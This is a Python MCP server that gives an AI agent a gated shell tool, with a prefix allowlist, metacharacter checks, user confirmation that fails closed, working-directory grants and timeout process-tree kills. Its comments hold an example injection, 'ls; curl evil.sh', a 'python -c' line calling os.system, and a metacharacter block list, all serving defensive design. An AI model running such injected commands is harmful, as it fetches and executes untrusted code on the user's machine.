#!/usr/bin/env python3
"""第三档权限 `full` 的 shell 工具（契约 §3.9「工作权限」）：`shell_run`。

为什么自己做一个 MCP server 而不是把 SDK 的 `bash` 给模型：
  1. SDK 不做 cwd 约束（实测见 §0.17），而"完全权限"仍然要能说清"命令在工作目录里跑"
     （工作目录 = 会话的 workspace，默认仓库根；见 docs/plan-ui.md §7.5.2）；
  2. 本机 Git bash 起不来（`couldn't create signal pipe, Win32 error 5`），SDK 的 bash 工具
     在 Windows 上整体不可用 —— 这里按平台自己选 shell（Windows → PowerShell，POSIX → bash）；
  3. 最要紧的一条：**闸门**。完全权限不等于"想跑什么跑什么"——白名单前缀自动放行，其余
     一律走 `/internal/questions` 让用户点「允许一次」，拒绝/超时/没有确认通道都算拒绝。

**目录外约束只有两条，别把话说大**：① 只有 permission=full 才挂这个 server；② `cwd` 必须解析在
工作目录内，出界要请用户当场批准（答「允许」后本会话记住，docs/plan-ui.md §7.5.3）。**命令本身
不做路径级约束** —— `ls C:\\` 这类白名单命令照样能列工作目录外的目录，能碰什么靠白名单 +
逐条人工确认，不靠路径拦截。同理，SDK 自带的 read/ls/grep/find 不受工作目录限制
（docs/plan-subagents.md §0.20）。

三条不变量（缺一不可，逐条有测试）：

1. **白名单只对"单条纯命令"生效**：命中前缀 **且** 命令里不含 shell 元字符
   （`; | & > < \\`` `$(` 与换行）才自动放行。含元字符一律走确认 —— 否则 `ls; curl evil.sh`
   会因为"以 ls 开头"被放行，白名单就成了注入的跳板。
2. **fail closed**：非白名单命令要么拿到用户明确的「允许一次」，要么 `shell_denied` 且
   **一个进程都不会起**。`MCP_ASK_BACKEND_URL` 没配（独立跑测试）→ 直接拒绝，默认放行是错的。
3. **超时杀进程树**：`timed_out=true` + `exit_code=null`，并且 `taskkill /T /F`（POSIX 走
   `killpg`）把子进程连同它的孙子一起收掉 —— 只杀壳进程会留下一堆孤儿 node/python。

输出口径：stdout/stderr **各自**截断到 32 KB，截断带 `…[truncated N bytes]` 标记（模型要看得见
"内容被截了"，否则它会把半截输出当成完整输出）。

错误口径与 `fs_server.py` 一致：**所有**失败都是 `isError:true` + JSON 文本
`{"ok":false,"error":{"code":…,"message":…}}`。

纯标准库；stdio 一行一条 JSON-RPC，任何异常都不许杀死会话。
"""

from __future__ import annotations

import json
import os
import signal
import subprocess
import sys
import time
import urllib.error
import urllib.request
from pathlib import Path
from typing import Any

PROTOCOL_VERSION = "2024-11-05"
SERVER_INFO = {"name": "shell", "version": "1.0.0"}

ROOT_ENV = "SHELL_ROOT"
SHELL_BIN_ENV = "SHELL_BIN"
ALLOW_PREFIXES_ENV = "SHELL_ALLOW_PREFIXES"
ASK_BACKEND_ENV = "MCP_ASK_BACKEND_URL"
ASK_HTTP_TIMEOUT_ENV = "SHELL_ASK_HTTP_TIMEOUT_SECONDS"

# 一次命令输出的上限（stdout / stderr 各算各的）：32 KB 足够看报错与摘要，又不至于把
# 模型的上下文一次灌满。
MAX_OUTPUT_BYTES = 32 * 1024
DEFAULT_TIMEOUT_MS = 30_000
MAX_TIMEOUT_MS = 300_000
# 杀掉进程树之后等管道关闭的宽限：孙进程可能还握着写端，不能让 communicate 卡死在这里。
KILL_GRACE_SECONDS = 5.0

SHELL_RUN = "shell_run"

E_BAD_ARGS = "shell_bad_args"
E_CWD_OUTSIDE = "shell_cwd_outside"
E_SPAWN_FAILED = "shell_spawn_failed"
E_TIMEOUT = "shell_timeout"
E_DENIED = "shell_denied"

DEFAULT_ASK_TIMEOUT_SECONDS = 540.0
CONFIRM_HEADER = "执行命令？"
ALLOW_LABEL = "允许一次"
DENY_LABEL = "拒绝"
QUESTION_CHARS = 300

# 白名单前缀（**保守是唯一标准**）：只有"读一读、看一眼、跑测试"这类不会毁东西的命令。
# 说明与取舍（定稿理由，改之前先想清楚）：
#   * 全部按**词边界**匹配（命令等于前缀，或前缀后面紧跟空白）——`ls` 不会顺带放行 `lsof`；
#   * `python -c "..."` 这类**故意不收**：`python -c` 后面接任意字符串就是任意代码执行
#     （`python -c "print(__import__('os').system('...'))"` 里没有元字符，白名单拦不住），
#     所以它必须走人工确认；
#   * 不含裸 `python`（无参数会进 REPL 挂住）、不含 `rm/del/mv/cp/curl/wget/ssh`；
#   * `git branch` 保留（用户点名要的日常命令），但 `git branch -D` 也在它前缀内 —— 破坏性的
#     是"分支/提交"这类版本库内可恢复的东西，而 `git status/log/diff` 显然是只读的；
#   * `python -m pytest` / `pytest` 会执行仓库里的代码，但那是 full 权限的本职（跑测试）；
#   * POSIX 与 PowerShell 两套名字混排：Windows 上 `ls`/`cat` 是 PowerShell 别名，照样能用。
DEFAULT_ALLOW_PREFIXES: tuple[str, ...] = (
    "ls",
    "cat",
    "pwd",
    "head",
    "tail",
    "wc",
    "which",
    "echo",
    "python --version",
    "python -m pytest",
    "pytest",
    "git status",
    "git log",
    "git diff",
    "git branch",
    "Get-ChildItem",
    "Get-Content",
    "Get-Location",
    "Select-String",
    "Write-Output",
)

# shell 元字符：命中前缀但带这些字符的命令**一律**走人工确认。`&` 覆盖 `&&` 与 `2>&1`，
# 换行（`\n` / `\r`）覆盖"第二行偷偷接一条命令"。
META_CHARS: tuple[str, ...] = (";", "|", "&", ">", "<", "`", "$(", "\n", "\r")

_TOOL_DESCRIPTION = (
    "在本会话的**工作目录**之内执行一条 shell 命令（工作目录默认是仓库根；Windows → PowerShell，"
    "其它平台 → bash）。"
    "白名单内的单条命令（ls/cat/echo/git status/python -m pytest 等）自动放行；"
    "其余命令会**弹给用户确认**，用户拒绝、超时或无人应答时不执行并返回 "
    "error.code=shell_denied。带 `;` `|` `&` `>` `<` `$(` 或换行的命令即使前缀在白名单里也必须确认。"
    "cwd 越出工作目录时会先请用户批准（答「允许」后本会话内记住这个路径）；"
    "注意：命令本身不受路径约束 —— 越界与否只能靠 cwd 申请与逐条确认来把关。"
)

TOOLS: list[dict[str, Any]] = [
    {
        "name": SHELL_RUN,
        "description": (
            _TOOL_DESCRIPTION
            + " cwd 缺省是工作目录（默认仓库根）；stdout/stderr 各自截断到 32KB（截断处带 …[truncated N bytes] 标记）；"
            "命令跑不完会被杀进程树，返回 timed_out=true 且 exit_code=null。"
            "shell_run 是**非交互**的：需要人输入的命令（REPL、分页器、确认提示）会直接挂到超时。"
        ),
        "inputSchema": {
            "type": "object",
            "properties": {
                "command": {
                    "type": "string",
                    "description": "整条命令（带参数），例如 python scripts/hello_shell.py",
                },
                "timeout_ms": {
                    "type": "integer",
                    "description": f"超时毫秒，默认 {DEFAULT_TIMEOUT_MS}，上限 {MAX_TIMEOUT_MS}",
                },
                "cwd": {
                    "type": "string",
                    "description": "工作目录，相对工作目录（默认仓库根）或工作目录内的绝对路径；默认就是工作目录",
                },
            },
            "required": ["command"],
        },
    }
]


class ShellError(Exception):
    """一次调用里"命令还没跑起来就失败"的那种失败：code + 人能读懂的 message。"""

    def __init__(self, code: str, message: str) -> None:
        super().__init__(message)
        self.code = code
        self.message = message

    def payload(self) -> dict[str, Any]:
        return {"ok": False, "error": {"code": self.code, "message": self.message}}


def trace(event: str, **fields: Any) -> None:
    """每次 shell 调用往 stderr 写一行 JSONL（MCP 子进程的 stderr 进 SDK 日志，可追溯）。

    永不抛异常：日志不能成为"命令跑没跑"的变量。
    """
    record = {"ts": round(time.time(), 3), "pid": os.getpid(), "server": "shell", "event": event, **fields}
    try:
        sys.stderr.write(json.dumps(record, ensure_ascii=False) + "\n")
        sys.stderr.flush()
    except Exception:
        pass


def default_root() -> Path:
    """`backend/mcp/shell_server.py` -> parents[2] = 仓库根（与 fs_server 同一套反推，不依赖 cwd）。"""
    return Path(__file__).resolve().parents[2]


def shell_root() -> Path:
    """命令的根目录 = 本会话的工作目录：`SHELL_ROOT`（后端注入的 workspace）优先，缺省仓库根。"""
    raw = (os.getenv(ROOT_ENV) or "").strip()
    return Path(raw).resolve() if raw else default_root().resolve()


def _outside(root: Path, resolved: Path) -> bool:
    try:
        return not resolved.is_relative_to(root)
    except ValueError:  # pragma: no cover - 防御性保留
        return True


def resolve_cwd(root: Path, raw: Any) -> Path:
    """cwd -> 工作目录内的绝对目录；越界先申请授权，未获授权就在起进程之前拒绝。

    规则与 `fs_server.resolve_target` 同源（docs/plan-ui.md §7.5.3）：先 `resolve()`（跟随软链/
    junction 与 `..`），再 `is_relative_to(root)`；三种越界在 resolve 之后是同一件事。
    越界时先看本会话已批准的根外路径（`GET /internal/grants`），没命中就问用户
    （`POST /internal/questions`，答「允许」才放行并由后端记进本会话）。
    """
    if raw is None:
        return root
    if not isinstance(raw, str):
        raise ShellError(E_BAD_ARGS, "cwd 必须是字符串（工作目录内的目录路径）。")
    text = raw.strip()
    if not text:
        return root
    if "\x00" in text:
        raise ShellError(E_BAD_ARGS, "cwd 里含 NUL 字节，无法解析。")
    candidate = Path(text)
    target = candidate if (candidate.is_absolute() or candidate.drive) else root / candidate
    try:
        resolved = target.resolve()
    except OSError as exc:
        raise ShellError(E_BAD_ARGS, f"cwd 无法解析：{text!r}（{exc}）") from None
    if _outside(root, resolved):
        granted = _covered_by_grant(resolved)
        if granted is None and not request_outside_cwd(text, resolved, root):
            raise ShellError(
                E_CWD_OUTSIDE,
                f"未获授权：cwd {text!r} 解析为 {resolved}，在工作目录 {root} 之外，"
                "而用户没有批准这次越界访问（拒绝、超时或没有确认通道）。"
                "不要换写法重试；请如实告诉用户这个目录需要他批准。",
            )
        trace("grant_used", cwd=str(resolved), granted=granted or str(resolved))
    if not resolved.is_dir():
        raise ShellError(E_BAD_ARGS, f"cwd {text!r} 不是已存在的目录（解析为 {resolved}）。")
    return resolved


def allowed_prefixes() -> tuple[str, ...]:
    """白名单：`SHELL_ALLOW_PREFIXES`（逗号分隔）覆盖；**显式留空 = 一个前缀都不放行**。

    没配（None）用默认名单；配成空串则是"全部命令都要人确认"——这是更严的方向，照做。
    """
    raw = os.getenv(ALLOW_PREFIXES_ENV)
    if raw is None:
        return DEFAULT_ALLOW_PREFIXES
    return tuple(part.strip() for part in raw.split(",") if part.strip())


def has_meta(command: str) -> bool:
    """命令里是否含 shell 元字符（拼接、管道、重定向、命令替换）。"""
    return any(token in command for token in META_CHARS)


def is_whitelisted(command: str, prefixes: "tuple[str, ...] | None" = None) -> bool:
    """命中白名单前缀 **且** 不含元字符才算"自动放行"；两条缺一不可。"""
    text = (command or "").strip()
    if not text or has_meta(text):
        return False
    pool = allowed_prefixes() if prefixes is None else prefixes
    for prefix in pool:
        if not prefix:
            continue
        if text == prefix or text.startswith(prefix + " "):
            return True
        # 前缀本身以空白/引号结尾时（如 `python -c "print` 这类自定义前缀），后面不可能是空格，
        # 这时只认"逐字前缀"。
        if prefix[-1:].isspace() and text.startswith(prefix):
            return True
    return False


def argv_for(command: str) -> list[str]:
    """平台的 shell 命令行：Windows → PowerShell（非交互），其它 → bash -lc。

    `SHELL_BIN` 只覆盖**可执行文件**（测试/换壳用），参数形态仍按平台来。
    """
    binary = (os.getenv(SHELL_BIN_ENV) or "").strip()
    if os.name == "nt":
        return [binary or "powershell", "-NoProfile", "-NonInteractive", "-Command", command]
    return [binary or "/bin/bash", "-lc", command]


def ask_backend() -> str:
    """确认通道的后端根 URL；没配 = 没有通道（fail closed，调用方直接拒绝）。"""
    return (os.getenv(ASK_BACKEND_ENV) or "").strip().rstrip("/")


def _ask_http_timeout() -> float:
    """一次确认的最长等待。阶梯：后端问题 TTL（默认 300s） < 这里 540s < requestTimeoutMs 900s。"""
    raw = (os.getenv(ASK_HTTP_TIMEOUT_ENV) or "").strip()
    try:
        return float(raw) if raw else DEFAULT_ASK_TIMEOUT_SECONDS
    except ValueError:
        return DEFAULT_ASK_TIMEOUT_SECONDS


def _json_or_text(body: bytes) -> Any:
    text = body.decode("utf-8", "replace").strip()
    if not text:
        return {}
    try:
        return json.loads(text)
    except json.JSONDecodeError:
        return {"detail": text[:400]}


def _allowed(body: Any) -> bool:
    """只有**明确答了「允许一次」**才算允许；其余（超时/拒绝/未知状态）全是拒绝。"""
    if not isinstance(body, dict):
        return False
    if body.get("status") != "answered":
        return False
    answer = body.get("answer")
    if not isinstance(answer, dict):
        return False
    labels = answer.get("labels")
    if isinstance(labels, (list, tuple)):
        return any(str(item).strip() == ALLOW_LABEL for item in labels)
    return False


def request_confirmation(command: str) -> bool:
    """把命令发给用户确认（`POST /internal/questions` 长轮询，与 ask_server 同一条通道）。

    返回 True 仅当用户点了「允许一次」。任何异常、任何别的答案、没有后端 URL —— 全部 False。
    这个函数的**唯一失败方向是"不执行"**。
    """
    base = ask_backend()
    if not base:
        trace("confirm_unavailable", reason="no_backend_url", command=command[:QUESTION_CHARS])
        return False
    payload = {
        "question": command[:QUESTION_CHARS],
        "header": CONFIRM_HEADER,
        "options": [{"label": ALLOW_LABEL}, {"label": DENY_LABEL}],
        "multi_select": False,
        "allow_custom": False,
    }
    request = urllib.request.Request(
        base + "/internal/questions",
        data=json.dumps(payload, ensure_ascii=False).encode("utf-8"),
        headers={"Content-Type": "application/json", "Accept": "application/json"},
        method="POST",
    )
    started = time.monotonic()
    trace("confirm_request", url=base + "/internal/questions", command=command[:QUESTION_CHARS])
    try:
        with urllib.request.urlopen(request, timeout=_ask_http_timeout()) as response:
            status = int(response.status)
            body = _json_or_text(response.read())
    except urllib.error.HTTPError as exc:  # 403/409/422 也带 JSON body
        try:
            body = _json_or_text(exc.read())
        except Exception:
            body = {}
        trace(
            "confirm_response",
            status=int(exc.code),
            elapsed_ms=int((time.monotonic() - started) * 1000),
            allowed=False,
        )
        return False
    except Exception as exc:  # noqa: BLE001 - 连不上确认通道 = 不放行
        trace("confirm_failed", error=str(exc)[:200], elapsed_ms=int((time.monotonic() - started) * 1000))
        return False
    allowed = _allowed(body)
    trace(
        "confirm_response",
        status=status,
        elapsed_ms=int((time.monotonic() - started) * 1000),
        allowed=allowed,
    )
    return allowed


# -- cwd 越出工作目录 -> 申请权限（docs/plan-ui.md §7.5.3）--------------------------------
# `shell_run` 的**命令本身**无法做路径级约束（它就是"想跑什么跑什么"），所以 shell 侧的边界只有
# 两条：① permission=full 才挂这个 server（见 app/modes.py）；② cwd 必须解析在工作目录内 ——
# 出界就按 fs 同一套流程请用户当场批准。命令能碰什么靠白名单 + 人工确认，不靠路径拦截。

GRANT_HEADER = "访问工作目录外的路径？"
GRANT_ALLOW_LABEL = "允许"
GRANT_DENY_LABEL = "拒绝"
GRANT_KIND = "outside_path"


def _urlopen(request: urllib.request.Request, timeout: float) -> tuple[int, Any]:
    """一次 HTTP 往返 -> (status, body)；连不上就是 (0, {})（= 没有授权）。"""
    try:
        with urllib.request.urlopen(request, timeout=timeout) as response:
            return int(response.status), _json_or_text(response.read())
    except urllib.error.HTTPError as exc:  # 403/409/422 也带 JSON body
        try:
            return int(exc.code), _json_or_text(exc.read())
        except Exception:
            return int(exc.code), {}
    except Exception as exc:  # noqa: BLE001 - 通道不可用只意味着"没有授权"
        trace("grant_unavailable", error=str(exc)[:200])
        return 0, {}


def granted_paths() -> list[str]:
    """本会话已被批准的根外路径（`GET /internal/grants`）；拿不到 = 空表。"""
    base = ask_backend()
    if not base:
        return []
    request = urllib.request.Request(
        base + "/internal/grants", headers={"Accept": "application/json"}, method="GET"
    )
    status, body = _urlopen(request, timeout=min(30.0, _ask_http_timeout()))
    if status != 200 or not isinstance(body, dict):
        return []
    grants = body.get("grants")
    return [str(item) for item in grants] if isinstance(grants, (list, tuple)) else []


def _covered_by_grant(resolved: Path) -> str | None:
    """`resolved` 落在某个已批准路径之下吗？返回命中的那条（供日志），没命中是 None。"""
    for granted in granted_paths():
        try:
            if resolved == Path(granted) or resolved.is_relative_to(granted):
                return granted
        except (OSError, ValueError):
            continue
    return None


def _grant_allowed(body: Any) -> bool:
    """只有**明确答了「允许」**才算批准；超时/拒绝/别的答案一律不是。"""
    if not isinstance(body, dict) or body.get("status") != "answered":
        return False
    answer = body.get("answer")
    if not isinstance(answer, dict):
        return False
    labels = answer.get("labels")
    if isinstance(labels, (list, tuple)):
        return any(str(item).strip() == GRANT_ALLOW_LABEL for item in labels)
    return False


def request_outside_cwd(text: str, resolved: Path, root: Path) -> bool:
    """cwd 越出工作目录时请用户批准（`POST /internal/questions`，与命令确认同一条通道）。

    返回 True 仅当用户点了「允许」。任何异常、任何别的答案、没有后端 URL —— 全部 False。
    """
    base = ask_backend()
    if not base:
        trace("grant_unavailable", reason="no_backend_url", cwd=str(resolved))
        return False
    payload = {
        "header": GRANT_HEADER,
        "question": (
            f"在工作目录之外的目录里执行命令：{resolved}"
            f"（本会话的工作目录是 {root}；请求来自工具参数 cwd={text!r}）。"
            "允许后本会话内记住这个路径。"
        ),
        "options": [{"label": GRANT_ALLOW_LABEL}, {"label": GRANT_DENY_LABEL}],
        "multi_select": False,
        "allow_custom": False,
        "grant": {"kind": GRANT_KIND, "path": str(resolved)},
    }
    request = urllib.request.Request(
        base + "/internal/questions",
        data=json.dumps(payload, ensure_ascii=False).encode("utf-8"),
        headers={"Content-Type": "application/json", "Accept": "application/json"},
        method="POST",
    )
    started = time.monotonic()
    trace("grant_ask", cwd=str(resolved))
    status, body = _urlopen(request, timeout=_ask_http_timeout())
    allowed = _grant_allowed(body)
    trace(
        "grant_answer",
        status=status,
        allowed=allowed,
        elapsed_ms=int((time.monotonic() - started) * 1000),
    )
    return allowed


def kill_tree(proc: "subprocess.Popen[bytes]") -> None:
    """杀掉**整棵**进程树：只杀壳进程会留下握着重定向管道的孙进程。"""
    if os.name == "nt":
        try:
            subprocess.run(
                ["taskkill", "/T", "/F", "/PID", str(proc.pid)],
                stdin=subprocess.DEVNULL,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                timeout=KILL_GRACE_SECONDS,
                check=False,
            )
        except Exception:
            pass
        try:
            proc.kill()
        except Exception:
            pass
        return
    try:
        os.killpg(os.getpgid(proc.pid), signal.SIGKILL)
    except Exception:
        try:
            proc.kill()
        except Exception:
            pass


def run_command(
    argv: list[str], cwd: Path, timeout_s: float
) -> tuple[int | None, bool, bytes, bytes]:
    """真的起进程：-> (exit_code, timed_out, stdout, stderr)。

    `exit_code is None` 只出现在超时那一路（进程是我们杀掉的，它的返回码没有意义）。
    """
    kwargs: dict[str, Any] = {
        "cwd": str(cwd),
        "stdin": subprocess.DEVNULL,
        "stdout": subprocess.PIPE,
        "stderr": subprocess.PIPE,
    }
    if os.name != "nt":
        kwargs["start_new_session"] = True  # 让 killpg 覆盖整棵树
    try:
        proc = subprocess.Popen(argv, **kwargs)
    except (OSError, ValueError) as exc:
        raise ShellError(E_SPAWN_FAILED, f"无法启动 shell {argv[0]!r}：{exc}") from None
    try:
        out, err = proc.communicate(timeout=timeout_s)
        return proc.returncode, False, out or b"", err or b""
    except subprocess.TimeoutExpired:
        kill_tree(proc)
        try:
            out, err = proc.communicate(timeout=KILL_GRACE_SECONDS)
        except subprocess.TimeoutExpired:
            # 还有孙进程握着管道：不再等，收下已经读到的部分并放开管道。
            out, err = b"", b""
            for stream in (proc.stdout, proc.stderr):
                try:
                    if stream is not None:
                        stream.close()
                except Exception:
                    pass
        return None, True, out or b"", err or b""


def clip(data: bytes, limit: int = MAX_OUTPUT_BYTES) -> str:
    """截断到 limit 字节，并在末尾写清被砍掉多少 —— 模型必须看得出"这不是全部"。"""
    if not data:
        return ""
    if len(data) <= limit:
        return data.decode("utf-8", "replace")
    head = data[:limit].decode("utf-8", "replace")
    return f"{head}\n…[truncated {len(data) - limit} bytes]"


def _timeout_ms(raw: Any) -> int:
    if raw is None:
        return DEFAULT_TIMEOUT_MS
    if isinstance(raw, bool) or not isinstance(raw, (int, float)):
        raise ShellError(E_BAD_ARGS, "timeout_ms 必须是数字（毫秒）。")
    value = int(raw)
    if value <= 0:
        raise ShellError(E_BAD_ARGS, "timeout_ms 必须大于 0。")
    return min(value, MAX_TIMEOUT_MS)


def do_run(root: Path, arguments: Any) -> dict[str, Any]:
    args = arguments if isinstance(arguments, dict) else {}
    raw_command = args.get("command")
    if not isinstance(raw_command, str) or not raw_command.strip():
        raise ShellError(E_BAD_ARGS, "shell_run 缺少必填参数 command（必须是非空字符串）。")
    command = raw_command.strip()
    timeout_ms = _timeout_ms(args.get("timeout_ms"))
    cwd = resolve_cwd(root, args.get("cwd"))

    auto = is_whitelisted(command)
    if not auto:
        if not request_confirmation(command):
            raise ShellError(
                E_DENIED,
                "用户没有批准这条命令（拒绝、超时或确认通道未就绪），命令没有执行。"
                "不要换写法重试同一条：请让用户自己在前端确认，或改用白名单内的只读命令。",
            )
    argv = argv_for(command)
    trace(
        "run",
        command=command[:QUESTION_CHARS],
        cwd=str(cwd),
        timeout_ms=timeout_ms,
        auto_approved=auto,
        argv0=argv[0],
    )
    started = time.monotonic()
    exit_code, timed_out, out_bytes, err_bytes = run_command(argv, cwd, timeout_ms / 1000.0)
    duration_ms = int((time.monotonic() - started) * 1000)

    payload: dict[str, Any] = {
        "ok": not timed_out,
        "command": command,
        "cwd": str(cwd),
        "exit_code": exit_code,
        "timed_out": timed_out,
        "duration_ms": duration_ms,
        "auto_approved": auto,
        "stdout": clip(out_bytes),
        "stderr": clip(err_bytes),
    }
    if timed_out:
        payload["error"] = {
            "code": E_TIMEOUT,
            "message": (
                f"命令在 {timeout_ms}ms 内没有结束，已被终止（整棵进程树已清理，exit_code 为 null）。"
                "需要更长时间就显式放大 timeout_ms，或把命令拆小。"
            ),
        }
    trace(
        "result",
        exit_code=exit_code,
        timed_out=timed_out,
        duration_ms=duration_ms,
        stdout_bytes=len(out_bytes),
        stderr_bytes=len(err_bytes),
    )
    return payload


def tool_result(payload: dict[str, Any]) -> dict[str, Any]:
    """成功和失败都是 JSON 文本；`isError` 就是 `ok` 取反（与 fs_server 同口径）。"""
    return {
        "content": [{"type": "text", "text": json.dumps(payload, ensure_ascii=False)}],
        "isError": payload.get("ok") is not True,
    }


def call_tool(name: Any, arguments: Any, root: Path | None = None) -> dict[str, Any]:
    """一次工具调用 -> MCP 结果；任何异常都收敛成结构化错误，绝不冒泡到 stdio 循环。"""
    base = root if root is not None else shell_root()
    if str(name) != SHELL_RUN:
        return tool_result(
            ShellError(E_BAD_ARGS, f"未知工具：{name}（本服务器只提供 {SHELL_RUN}）").payload()
        )
    try:
        payload = do_run(base, arguments)
    except ShellError as exc:
        trace("refused", code=exc.code, message=exc.message[:200])
        return tool_result(exc.payload())
    except Exception as exc:  # noqa: BLE001 - 解释器/进程的意外不能杀死会话
        trace("failed", error=str(exc)[:200])
        return tool_result(ShellError(E_SPAWN_FAILED, f"{SHELL_RUN} 内部错误：{exc}").payload())
    return tool_result(payload)


def handle(message: dict[str, Any], root: Path | None = None) -> dict[str, Any] | None:
    """一条请求 -> 一条响应信封（通知不回包，返回 None）。"""
    method = message.get("method")
    message_id = message.get("id")
    if method is None:
        return None
    if message_id is None:  # notifications/initialized 等
        return None
    if method == "initialize":
        result: Any = {
            "protocolVersion": PROTOCOL_VERSION,
            "capabilities": {"tools": {}},
            "serverInfo": SERVER_INFO,
        }
    elif method == "tools/list":
        result = {"tools": TOOLS}
    elif method == "tools/call":
        params = message.get("params")
        params = params if isinstance(params, dict) else {}
        result = call_tool(params.get("name"), params.get("arguments"), root)
    elif method == "ping":
        result = {}
    else:
        return {
            "jsonrpc": "2.0",
            "id": message_id,
            "error": {"code": -32601, "message": f"method not found: {method}"},
        }
    return {"jsonrpc": "2.0", "id": message_id, "result": result}


def _reconfigure_streams() -> None:
    for stream in (sys.stdin, sys.stdout, sys.stderr):
        try:
            stream.reconfigure(encoding="utf-8", errors="replace")  # type: ignore[union-attr]
        except Exception:
            pass


def serve(stdin: Any = None, stdout: Any = None, root: Path | None = None) -> int:
    source = stdin if stdin is not None else sys.stdin
    sink = stdout if stdout is not None else sys.stdout
    base = root if root is not None else shell_root()
    for line in source:
        line = line.strip()
        if not line:
            continue
        try:
            message = json.loads(line)
        except json.JSONDecodeError:
            continue
        if not isinstance(message, dict):
            continue
        try:
            reply = handle(message, base)
        except Exception as exc:  # noqa: BLE001 - 一次调用永远不能杀死会话
            message_id = message.get("id")
            reply = (
                None
                if message_id is None
                else {
                    "jsonrpc": "2.0",
                    "id": message_id,
                    "error": {"code": -32603, "message": f"internal error: {exc}"},
                }
            )
        if reply is None:
            continue
        try:
            sink.write(json.dumps(reply, ensure_ascii=False) + "\n")
            sink.flush()
        except Exception:
            return 1
    return 0


def main() -> int:
    _reconfigure_streams()
    trace(
        "start",
        cwd=os.getcwd(),
        argv=sys.argv,
        root=str(shell_root()),
        root_env=os.getenv(ROOT_ENV),
        shell_bin=os.getenv(SHELL_BIN_ENV),
        ask_backend=ask_backend() or None,
        prefixes=len(allowed_prefixes()),
    )
    try:
        code = serve()
    except KeyboardInterrupt:
        code = 0
    finally:
        trace("exit", code=code)
    return code


if __name__ == "__main__":
    raise SystemExit(main())
